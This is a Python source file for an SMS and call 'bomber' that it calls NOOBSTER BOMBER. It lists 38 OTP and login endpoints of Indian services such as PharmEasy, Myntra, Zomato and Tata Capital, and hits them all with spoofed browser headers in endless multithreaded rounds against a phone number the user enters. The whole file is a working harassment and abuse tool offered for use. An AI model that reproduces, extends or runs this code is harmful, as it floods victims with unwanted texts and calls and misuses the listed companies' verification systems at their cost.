import requests
import json
import threading
import time
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

HEADERS_DEFAULT = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36',
    'Accept-Encoding': 'gzip, deflate, br',
    'accept-language': 'en-IN,en;q=0.5',
    'Content-Type': 'application/json',
}

def build_endpoints(phone):
    p = phone  # full number, no country code prefix unless noted
    return [
        # ── AYUXSMS ──────────────────────────────────────────────────────────
        {
            'name': 'AyuxSMS',
            'method': 'POST',
            'url': 'https://ayuxsms.vercel.app/api/smsb',
            'headers': {**HEADERS_DEFAULT, 'origin': 'https://ayuxsms.vercel.app', 'referer': 'https://ayuxsms.vercel.app/'},
            'body': json.dumps({'number': p}),
        },
        # ── REAL VERIFIED ENDPOINTS ───────────────────────────────────────────
        {
            'name': 'PharmEasy',
            'method': 'POST',
            'url': 'https://pharmeasy.in/api/auth/requestOTP',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'contactNumber': p}),
        },
        {
            'name': 'Licious',
            'method': 'POST',
            'url': 'https://www.licious.in/api/login/signup',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'captcha_token': None}),
        },
        {
            'name': 'Unacademy',
            'method': 'POST',
            'url': 'https://unacademy.com/api/v1/user/get_app_link/',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p}),
        },
        {
            'name': 'MamaEarth',
            'method': 'POST',
            'url': 'https://auth.mamaearth.in/v1/auth/initiate-signup',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p}),
        },
        {
            'name': 'Cashify',
            'method': 'GET',
            'url': f'https://www.cashify.in/api/cu01/v1/app-link?mn={p}',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'GoKwik',
            'method': 'POST',
            'url': 'https://gkx.gokwik.co/v3/gkstrict/auth/otp/send',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'country': 'in'}),
        },
        {
            'name': 'Entri',
            'method': 'POST',
            'url': 'https://entri.app/api/v3/users/check-phone/',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p}),
        },
        {
            'name': 'Housing.com',
            'method': 'POST',
            'url': 'https://login.housing.com/api/v2/send-otp',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'country_url_name': 'in'}),
        },
        {
            'name': 'MediBuddy',
            'method': 'POST',
            'url': 'https://loginprod.medibuddy.in/unified-login/user/register',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({
                'source': 'medibuddyInWeb', 'platform': 'medibuddy',
                'phonenumber': p, 'flow': 'Retail-Login-Home-Flow',
                'idealLoginFlow': False,
                'advertiserId': '5a6a5f90-6036-L8cf-9ffd-60eacff1f24d',
                'mbUserId': None
            }),
        },
        {
            'name': 'Swipe',
            'method': 'POST',
            'url': 'https://app.getswipe.in/api/user/mobile_login',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p, 'resend': True}),
        },
        {
            'name': 'WorkIndia',
            'method': 'GET',
            'url': f'https://api.workindia.in/api/candidate/profile/login/verify-number/?mobile_no={p}&version_number=623',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'BigCash',
            'method': 'GET',
            'url': f'https://www.bigcash.live/sendsms.php?mobile={p}&ip=192.168.1.1',
            'headers': {**HEADERS_DEFAULT, 'Referer': 'https://www.bigcash.live/games/poker'},
            'body': None,
        },
        {
            'name': 'Univest',
            'method': 'GET',
            'url': f'https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'ServeTel',
            'method': 'POST',
            'url': 'https://api.servetel.in/v1/auth/otp',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/x-www-form-urlencoded; charset=utf-8'},
            'body': f'mobile_number={p}',
        },
        {
            'name': 'NoBroker',
            'method': 'POST',
            'url': 'https://www.nobroker.in/api/v3/account/otp/send',
            'headers': {
                **HEADERS_DEFAULT,
                'Content-Type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.nobroker.in',
                'referer': 'https://www.nobroker.in/',
            },
            'body': f'phone={p}&countryCode=IN',
        },
        {
            'name': 'PenPencil',
            'method': 'POST',
            'url': 'https://api.penpencil.co/v1/users/resend-otp?smsType=1',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/json; charset=utf-8'},
            'body': json.dumps({'organizationId': '5eb393ee95fab7468a79d189', 'mobile': p}),
        },
        {
            'name': 'Smytten',
            'method': 'POST',
            'url': 'https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'email': 'test@example.com'}),
        },
        {
            'name': 'KPNFresh',
            'method': 'POST',
            'url': 'https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0',
            'headers': {
                **HEADERS_DEFAULT,
                'x-app-id': 'd7547338-c70e-4130-82e3-1af74eda6797',
                'origin': 'https://www.kpnfresh.com',
                'referer': 'https://www.kpnfresh.com/',
            },
            'body': json.dumps({'phone_number': {'number': p, 'country_code': '+91'}}),
        },
        {
            'name': 'Animall',
            'method': 'POST',
            'url': 'https://animall.in/zap/auth/login',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'signupPlatform': 'NATIVE_ANDROID'}),
        },
        {
            'name': 'A23Games',
            'method': 'POST',
            'url': 'https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p, 'device_id': 'android123', 'model': 'Google,Android SDK built for x86,10'}),
        },
        {
            'name': 'Udaan',
            'method': 'POST',
            'url': 'https://auth.udaan.com/api/otp/send?client_id=udaan-v2',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8'},
            'body': f'mobile={p}',
        },
        {
            'name': 'HealthKart',
            'method': 'GET',
            'url': f'https://www.healthkart.com/veronica/user/validate/1/{p}/signup?plt=1&st=1',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'Swiggy CallVerify',
            'method': 'POST',
            'url': 'https://profile.swiggy.com/api/v3/app/request_call_verification',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/json; charset=utf-8'},
            'body': json.dumps({'mobile': p}),
        },
        {
            'name': 'OkCredit',
            'method': 'GET',
            'url': 'https://web.okcredit.in/api/authn/v1.0/otp:request',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'Jockey WhatsApp',
            'method': 'GET',
            'url': f'https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{p}?whatsapp=true',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'Myntra SMS',
            'method': 'POST',
            'url': 'https://www.myntra.com/gw/mobile-auth/otp/generate',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p}),
        },
        {
            'name': 'Myntra Voice',
            'method': 'POST',
            'url': 'https://www.myntra.com/gw/mobile-auth/voice-otp',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p}),
        },
        {
            'name': 'Zomato',
            'method': 'POST',
            'url': 'https://www.zomato.com/php/asyncLogin.php',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/x-www-form-urlencoded'},
            'body': f'phone={p}',
        },
        {
            'name': 'OYO',
            'method': 'POST',
            'url': 'https://www.oyorooms.com/api/pwa/generateotp',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'country_code': '+91'}),
        },
        {
            'name': 'Wellness Forever',
            'method': 'POST',
            'url': 'https://paalam.wellnessforever.in/crm/v2/firstRegisterCustomer',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/x-www-form-urlencoded'},
            'body': f'method=firstRegisterApi&data={{"customerMobile":"{p}","generateOtp":"true"}}',
        },
        {
            'name': 'Tata Capital',
            'method': 'POST',
            'url': 'https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p, 'isOtpViaCallAtLogin': 'true'}),
        },
        {
            'name': 'Lending Plate',
            'method': 'POST',
            'url': 'https://lendingplate.com/api.php',
            'headers': {**HEADERS_DEFAULT, 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'},
            'body': f'mobiles={p}&resend=Resend',
        },
        {
            'name': 'Byjus',
            'method': 'POST',
            'url': 'https://api.byjus.com/v2/otp/send',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'phone': p}),
        },
        {
            'name': 'Hungama OTP',
            'method': 'POST',
            'url': 'https://communication.api.hungama.com/v1/communication/otp',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobileNo': p, 'countryCode': '+91', 'appCode': 'un', 'messageId': '1', 'device': 'web'}),
        },
        {
            'name': 'Country Delight',
            'method': 'POST',
            'url': 'https://api.countrydelight.in/api/v1/customer/requestOtp',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobile': p, 'platform': 'Android', 'mode': 'new_user'}),
        },
        {
            'name': 'PayRup',
            'method': 'POST',
            'url': 'https://api.payrup.com/api/auth/otp/generate',
            'headers': HEADERS_DEFAULT,
            'body': json.dumps({'mobileNumber': p}),
        },
        {
            'name': 'MagicBricks Call',
            'method': 'GET',
            'url': f'https://api.magicbricks.com/bricks/verifyOnCall.html?mobile={p}',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
        {
            'name': 'AstroSage',
            'method': 'GET',
            'url': f'https://vartaapi.astrosage.com/sdk/registerAS?operation_name=signup&countrycode=91&pkgname=com.ojassoft.astrosage&appversion=23.7&lang=en&deviceid=android123&regsource=AK_Varta%20user%20app&key=-787506999&phoneno={p}',
            'headers': HEADERS_DEFAULT,
            'body': None,
        },
    ]


def fire(ep, results, lock):
    name = ep['name']
    ok = False
    status = 'ERR'
    err_msg = ''

    for attempt in range(2):  # 1 retry on fail
        try:
            sess = requests.Session()
            h = ep['headers']
            if ep['method'] == 'GET':
                r = sess.get(ep['url'], headers=h, timeout=5, allow_redirects=True)
            else:
                r = sess.post(ep['url'], data=ep['body'], headers=h, timeout=5, allow_redirects=True)
            status = r.status_code
            ok = status in (200, 201, 202, 204, 302)
            if ok:
                break
        except requests.exceptions.Timeout:
            err_msg = 'timeout'
        except requests.exceptions.ConnectionError:
            err_msg = 'conn error'
        except Exception as e:
            err_msg = str(e)[:35]

    if ok:
        tag = '\033[92m✓\033[0m'
        line = f"  {tag} [{status}] {name}"
    else:
        tag = '\033[91m✗\033[0m'
        line = f"  {tag} [{status}] {name}" + (f" → {err_msg}" if err_msg else '')

    with lock:
        results.append((ok, line))
        print(line)


def banner():
    print("""
\033[91m
███╗   ██╗ ██████╗  ██████╗ ██████╗ ███████╗████████╗███████╗██████╗ 
████╗  ██║██╔═══██╗██╔═══██╗██╔══██╗██╔════╝╚══██╔══╝██╔════╝██╔══██╗
██╔██╗ ██║██║   ██║██║   ██║██████╔╝███████╗   ██║   █████╗  ██████╔╝
██║╚██╗██║██║   ██║██║   ██║██╔══██╗╚════██║   ██║   ██╔══╝  ██╔══██╗
██║ ╚████║╚██████╔╝╚██████╔╝██████╔╝███████║   ██║   ███████╗██║  ██║
╚═╝  ╚═══╝ ╚═════╝  ╚═════╝ ╚═════╝ ╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
\033[0m
\033[93m
██████╗  ██████╗ ███╗   ███╗██████╗ ███████╗██████╗ 
██╔══██╗██╔═══██╗████╗ ████║██╔══██╗██╔════╝██╔══██╗
██████╔╝██║   ██║██╔████╔██║██████╔╝█████╗  ██████╔╝
██╔══██╗██║   ██║██║╚██╔╝██║██╔══██╗██╔══╝  ██╔══██╗
██████╔╝╚██████╔╝██║ ╚═╝ ██║██████╔╝███████╗██║  ██║
╚═════╝  ╚═════╝ ╚═╝     ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝
\033[0m
\033[96m╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║      💀  NOOBSTER BOMBER  💀   |   38 ENDPOINTS   |   v3.0      ║
║                                                              ║
║   DEVELOPER  :  @NOOBSATER                                   ║
║   CHANNEL    :  @NOOB11001                                   ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝\033[0m
""")


stop_event = threading.Event()


def run(phone, delay=0, workers=20):
    lock = threading.Lock()
    total_ok = 0
    total_all = 0
    round_num = 0

    print("\n\033[92m  ► Bombing started — press Ctrl+C to stop\033[0m\n")

    try:
        while not stop_event.is_set():
            round_num += 1
            endpoints = build_endpoints(phone)
            results = []

            print(f"\033[96m\n── Round {round_num} ── firing {len(endpoints)} endpoints ──\033[0m\n")

            with ThreadPoolExecutor(max_workers=workers) as pool:
                futs = [pool.submit(fire, ep, results, lock) for ep in endpoints]
                for f in as_completed(futs):
                    if stop_event.is_set():
                        break

            ok_count = sum(1 for x in results if x[0])
            total_ok += ok_count
            total_all += len(endpoints)

            print(f"\n\033[93m  ✦ Round {round_num} done → {ok_count}/{len(endpoints)} hit  |  Total: {total_ok}/{total_all}\033[0m")

            if delay > 0 and not stop_event.is_set():
                time.sleep(delay)

    except KeyboardInterrupt:
        pass

    print(f"\n\033[91m╔══════════════════════════════════════════╗")
    print(f"║  💀 BOMBING STOPPED                       ║")
    print(f"║  Rounds fired  : {round_num:<24}║")
    print(f"║  Total hit     : {total_ok}/{total_all:<20}║")
    print(f"╚══════════════════════════════════════════╝\033[0m\n")


def main():
    banner()
    phone = input("  Enter target number (10 digits, no +91): ").strip()
    if not phone.isdigit() or len(phone) != 10:
        print("  \033[91mBad number. Must be 10 digits.\033[0m")
        sys.exit(1)

    try:
        delay = float(input("  Delay between rounds in seconds (default 0): ").strip() or '0')
    except ValueError:
        delay = 0

    try:
        workers = int(input("  Parallel threads (default 20): ").strip() or '20')
    except ValueError:
        workers = 20

    print(f"\n\033[96m  Target  : +91{phone}")
    print(f"  Delay   : {delay}s between rounds")
    print(f"  Threads : {workers}")
    print(f"  Mode    : INFINITE (Ctrl+C to stop)\033[0m")

    confirm = input("\n  \033[93mConfirm? (y/N): \033[0m").strip().lower()
    if confirm != 'y':
        print("  Aborted.")
        sys.exit(0)

    run(phone, delay, workers)


if __name__ == '__main__':
    main()
